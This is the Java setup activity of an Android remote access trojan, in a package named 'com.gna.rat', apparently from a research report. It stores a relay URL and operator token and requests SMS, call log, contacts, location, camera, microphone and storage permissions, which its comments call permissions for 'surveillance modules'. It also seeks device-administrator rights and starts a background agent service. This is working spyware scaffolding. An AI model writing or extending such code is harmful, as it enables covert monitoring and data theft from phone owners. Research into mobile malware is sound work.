package com.gna.rat;

import android.app.Activity;
import android.app.admin.DevicePolicyManager;
import android.content.ComponentName;
import android.content.Context;
import android.content.Intent;
import android.os.Build;
import android.os.Bundle;
import android.view.View;
import android.widget.Button;
import android.widget.EditText;
import android.widget.TextView;
import android.widget.Toast;

import java.util.ArrayList;
import java.util.List;

/**
 * Setup screen.
 *
 * Collects the relay URL and operator token, requests the runtime
 * permissions the surveillance modules need, offers the device-administrator
 * registration, and starts the agent service.
 */
public class MainActivity extends Activity {

    private EditText relayUrl;
    private EditText token;
    private TextView status;
    private TextView deviceIdView;

    private static final int REQ_PERMS = 1001;
    private static final int REQ_ADMIN = 1002;

    /** The permissions the surveillance modules rely on (report Table 3.1). */
    private static final String[] PERMISSIONS = {
            android.Manifest.permission.READ_SMS,
            android.Manifest.permission.READ_CALL_LOG,
            android.Manifest.permission.READ_CONTACTS,
            android.Manifest.permission.ACCESS_FINE_LOCATION,
            android.Manifest.permission.ACCESS_COARSE_LOCATION,
            android.Manifest.permission.CAMERA,
            android.Manifest.permission.RECORD_AUDIO,
            android.Manifest.permission.READ_EXTERNAL_STORAGE,
            android.Manifest.permission.POST_NOTIFICATIONS,
    };

    @Override
    protected void onCreate(Bundle savedInstanceState) {
        super.onCreate(savedInstanceState);
        setContentView(R.layout.activity_main);

        relayUrl = findViewById(R.id.relayUrl);
        token = findViewById(R.id.token);
        status = findViewById(R.id.status);
        deviceIdView = findViewById(R.id.deviceId);

        relayUrl.setText(Config.relayUrl(this));
        token.setText(Config.operatorToken(this));
        deviceIdView.setText("Device ID: " + Config.deviceId(this));

        Button save = findViewById(R.id.saveBtn);
        save.setOnClickListener(new View.OnClickListener() {
            @Override
            public void onClick(View v) {
                Config.setRelayUrl(MainActivity.this,
                        relayUrl.getText().toString().trim());
                Config.setOperatorToken(MainActivity.this,
                        token.getText().toString().trim());
                Toast.makeText(MainActivity.this, "Saved",
                        Toast.LENGTH_SHORT).show();
                refreshStatus();
            }
        });

        Button perms = findViewById(R.id.permsBtn);
        perms.setOnClickListener(new View.OnClickListener() {
            @Override
            public void onClick(View v) {
                requestMissingPermissions();
            }
        });

        Button admin = findViewById(R.id.adminBtn);
        admin.setOnClickListener(new View.OnClickListener() {
            @Override
            public void onClick(View v) {
                requestAdmin();
            }
        });

        Button start = findViewById(R.id.startBtn);
        start.setOnClickListener(new View.OnClickListener() {
            @Override
            public void onClick(View v) {
                Config.setRelayUrl(MainActivity.this,
                        relayUrl.getText().toString().trim());
                Config.setOperatorToken(MainActivity.this,
                        token.getText().toString().trim());
                AgentService.start(MainActivity.this);
                Toast.makeText(MainActivity.this, "Agent service starting",
                        Toast.LENGTH_SHORT).show();
                refreshStatus();
            }
        });

        Button stop = findViewById(R.id.stopBtn);
        stop.setOnClickListener(new View.OnClickListener() {
            @Override
            public void onClick(View v) {
                AgentService.stop(MainActivity.this);
                Toast.makeText(MainActivity.this, "Agent service stopping",
                        Toast.LENGTH_SHORT).show();
            }
        });

        requestMissingPermissions();
        refreshStatus();
    }

    @Override
    protected void onResume() {
        super.onResume();
        refreshStatus();
    }

    private void refreshStatus() {
        StringBuilder sb = new StringBuilder();
        sb.append("Service: ").append(isServiceRunning() ? "running" : "stopped")
                .append("\n");
        sb.append("Registered: ")
                .append(Config.isRegistered(this) ? "yes" : "no").append("\n");
        sb.append("Device admin: ")
                .append(isAdminActive() ? "active" : "not granted").append("\n");
        List<String> missing = missingPermissions();
        sb.append("Missing permissions: ")
                .append(missing.isEmpty() ? "none" : String.valueOf(missing.size()));
        status.setText(sb.toString());
    }

    private boolean isServiceRunning() {
        android.app.ActivityManager am = (android.app.ActivityManager)
                getSystemService(ACTIVITY_SERVICE);
        if (am == null) {
            return false;
        }
        // The worker thread lives in the service process; checking the
        // service is alive via its notification is unreliable on new
        // Android, so use the running-process list.
        List<android.app.ActivityManager.RunningAppProcessInfo> procs =
                am.getRunningAppProcesses();
        if (procs == null) {
            return false;
        }
        for (android.app.ActivityManager.RunningAppProcessInfo p : procs) {
            if (p.processName.equals(getPackageName())) {
                return true;
            }
        }
        return false;
    }

    private boolean isAdminActive() {
        DevicePolicyManager dpm = (DevicePolicyManager)
                getSystemService(Context.DEVICE_POLICY_SERVICE);
        if (dpm == null) {
            return false;
        }
        return dpm.isAdminActive(new ComponentName(this, AdminReceiver.class));
    }

    private List<String> missingPermissions() {
        List<String> missing = new ArrayList<>();
        for (String p : PERMISSIONS) {
            // POST_NOTIFICATIONS only exists on API 33+.
            if (Build.VERSION.SDK_INT < Build.VERSION_CODES.TIRAMISU
                    && android.Manifest.permission.POST_NOTIFICATIONS.equals(p)) {
                continue;
            }
            if (checkSelfPermission(p)
                    != android.content.pm.PackageManager.PERMISSION_GRANTED) {
                missing.add(p.substring(p.lastIndexOf('.') + 1));
            }
        }
        return missing;
    }

    private void requestMissingPermissions() {
        List<String> want = new ArrayList<>();
        for (String p : PERMISSIONS) {
            if (Build.VERSION.SDK_INT < Build.VERSION_CODES.TIRAMISU
                    && android.Manifest.permission.POST_NOTIFICATIONS.equals(p)) {
                continue;
            }
            if (checkSelfPermission(p)
                    != android.content.pm.PackageManager.PERMISSION_GRANTED) {
                want.add(p);
            }
        }
        if (want.isEmpty()) {
            Toast.makeText(this, "All permissions already granted",
                    Toast.LENGTH_SHORT).show();
            return;
        }
        requestPermissions(want.toArray(new String[0]), REQ_PERMS);
    }

    private void requestAdmin() {
        DevicePolicyManager dpm = (DevicePolicyManager)
                getSystemService(Context.DEVICE_POLICY_SERVICE);
        if (dpm == null) {
            Toast.makeText(this, "No device policy service", Toast.LENGTH_SHORT).show();
            return;
        }
        ComponentName admin = new ComponentName(this, AdminReceiver.class);
        if (dpm.isAdminActive(admin)) {
            Toast.makeText(this, "Device admin already active",
                    Toast.LENGTH_SHORT).show();
            return;
        }
        Intent i = new Intent(DevicePolicyManager.ACTION_ADD_DEVICE_ADMIN);
        i.putExtra(DevicePolicyManager.EXTRA_DEVICE_ADMIN, admin);
        try {
            startActivityForResult(i, REQ_ADMIN);
        } catch (Throwable t) {
            Toast.makeText(this, "Cannot request device admin",
                    Toast.LENGTH_SHORT).show();
        }
    }

    @Override
    public void onRequestPermissionsResult(int requestCode, String[] permissions,
                                           int[] grantResults) {
        super.onRequestPermissionsResult(requestCode, permissions, grantResults);
        if (requestCode == REQ_PERMS) {
            refreshStatus();
        }
    }
}
